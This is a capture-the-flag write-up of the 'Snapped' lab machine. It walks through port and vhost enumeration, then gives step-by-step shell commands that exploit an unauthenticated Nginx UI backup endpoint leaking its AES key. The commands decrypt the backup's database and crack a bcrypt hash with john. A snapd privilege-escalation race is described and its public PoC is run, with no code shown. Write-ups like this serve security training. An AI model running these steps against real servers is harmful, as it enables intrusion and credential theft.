### 1. Enumeration

An initial scan was performed using **scapot** to identify open ports on the target and uncover potential attack vectors:

```
scapot -t 10.129.35.74 -m full --threads 1000 -b -o port
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped.png" style="max-width:100%; border-radius:8px;">

After identifying two open ports, we leveraged Nmap's NSE scripts for a more in-depth enumeration:

```
sudo nmap -p22,80 -sSVC --min-rate 5000 -Pn -n -vvv 10.129.35.74

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://snapped.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We found the domain `snapped.htb` and added it to `/etc/hosts`:

```
echo "10.129.35.74 snapped.htb" | sudo tee -a /etc/hosts
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped2.png" style="max-width:100%; border-radius:8px;">

Since the web server and directory brute-forcing yielded no useful results, we moved on to virtual host enumeration, which revealed an `admin` vhost:

```
ffuf -ic -c -w SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://snapped.htb -H "Host: FUZZ.snapped.htb" -fw 4
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped3.png" style="max-width:100%; border-radius:8px;">

We added the `admin` vhost to `/etc/hosts`:

```
sudo sed -i 's/snapped.htb/snapped.htb admin.snapped.htb/' /etc/hosts
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped4.png" style="max-width:100%; border-radius:8px;">

It was a login form, so we used Burp Suite to inspect the traffic. Burp revealed the web application relies on a backend API, so we ran endpoint enumeration against it:

```
ffuf -ic -c -w SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://admin.snapped.htb/api/FUZZ -fl 1

backup   [Status: 200, Size: 18354]
```

We found a `backup` endpoint and verified it with curl:

```
curl -v http://admin.snapped.htb/api/backup
< HTTP/1.1 200 OK
< Content-Type: application/zip
< Content-Disposition: attachment; filename=backup-20260623-014938.zip
< X-Backup-Security: 1r+CIEy0fFfYNdivu2N2fKk6vNK3IJqxr3olWgZN6pc=:Vi/Vp3lPmFPikx2PJHNzHA==
```

The target runs a version of **Nginx UI** affected by **CVE-2026-27944 (CVSS 9.8)**. Two chained weaknesses make this critical: the `/api/backup` endpoint requires no authentication, and the AES-256 key and IV are disclosed in plaintext in the `X-Backup-Security` response header, formatted as `key:iv`.

### 2. Exploitation

**Step 1: Download the ZIP and capture the header in the same request.**

The key and IV are generated per backup, so the download and header must come from the **same** request:

```bash
curl -s http://admin.snapped.htb/api/backup -D headers.txt -o backup.zip
```

**Step 2: Extract the header and split the key and IV.**

```bash
head=$(grep -i x-backup-security headers.txt | cut -d' ' -f2 | tr -d '\r')
key=$(echo "$head" | cut -d: -f1)
iv=$(echo "$head" | cut -d: -f2)
echo "key=$key"
echo "iv=$iv"
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped6.png" style="max-width:100%; border-radius:8px;">

The `tr -d '\r'` strips the carriage return curl leaves in HTTP headers — without it the IV carries an invisible character and decryption fails.

**Step 3: Inspect the container before decrypting.**

```bash
file backup.zip
unzip -l backup.zip
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped5.png" style="max-width:100%; border-radius:8px;">

The outer ZIP is **not** encrypted (only the files inside are). We extract it:

```bash
unzip backup.zip -d container
tree container/
```

**Step 4: Decrypt a file manually with openssl.** The scheme is AES-256-CBC, and openssl expects the key and IV in **hex**, not base64:

```bash
key_hex=$(echo "$key" | base64 -d | xxd -p -c 256)
iv_hex=$(echo "$iv" | base64 -d | xxd -p -c 256)
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped7.png" style="max-width:100%; border-radius:8px;">

```bash
openssl enc -d -aes-256-cbc -in container/nginx-ui.zip -out nginx-ui-dec.zip -K "$key_hex" -iv "$iv_hex"
```

**Step 5: Verify and extract.**

```bash
file nginx-ui-dec.zip
unzip nginx-ui-dec.zip -d nginx-ui-final
ls -la nginx-ui-final/
```

This reveals `database.db`.

<img src="/budahacksecurity/uploads/md_images/snapped/snapped8.png" style="max-width:100%; border-radius:8px;">

Within the `users` table we discovered two accounts — `admin` and `jonathan` — with passwords stored as bcrypt hashes (`$2a$10$` prefix, cost factor 10). We crack `jonathan`'s hash:

```
john hash_bcrypt --wordlist=/usr/share/dict/rockyou.txt --format=bcrypt-opencl
```

With the recovered password we log in over SSH as `jonathan`.

### 3. Privilege Escalation

During local enumeration as `jonathan`, we identified the `snap-confine` binary with the SUID bit set, and `snap --version` revealed `snapd 2.63.1+24.04` on Ubuntu 24.04 — a version prior to the patched `2.73+ubuntu24.04.1`. This matches **CVE-2026-3888 (CVSS 7.8)**, a local privilege escalation found by the Qualys Threat Research Unit.

```
find / -perm -4000 2>/dev/null
/snap/snapd/21759/usr/lib/snapd/snap-confine

snap --version
snap    2.63.1+24.04
snapd   2.63.1+24.04
ubuntu  24.04
kernel  6.17.0-19-generic
```

The vulnerability is a TOCTOU race condition between `snap-confine` and `systemd-tmpfiles`: the cleanup daemon periodically removes `/tmp/.snap`, and an unprivileged attacker can recreate it with attacker-controlled libraries before `snap-confine` reinitializes the sandbox. Since `snap-confine` runs as root to build the isolation environment, the attacker-owned libraries get bind-mounted with root privileges.

Running the public PoC for CVE-2026-3888 wins the race and gives us a **root shell**, completing the Snapped machine.

<img src="/budahacksecurity/uploads/md_images/snapped/snapped9.png" style="max-width:100%; border-radius:8px;">
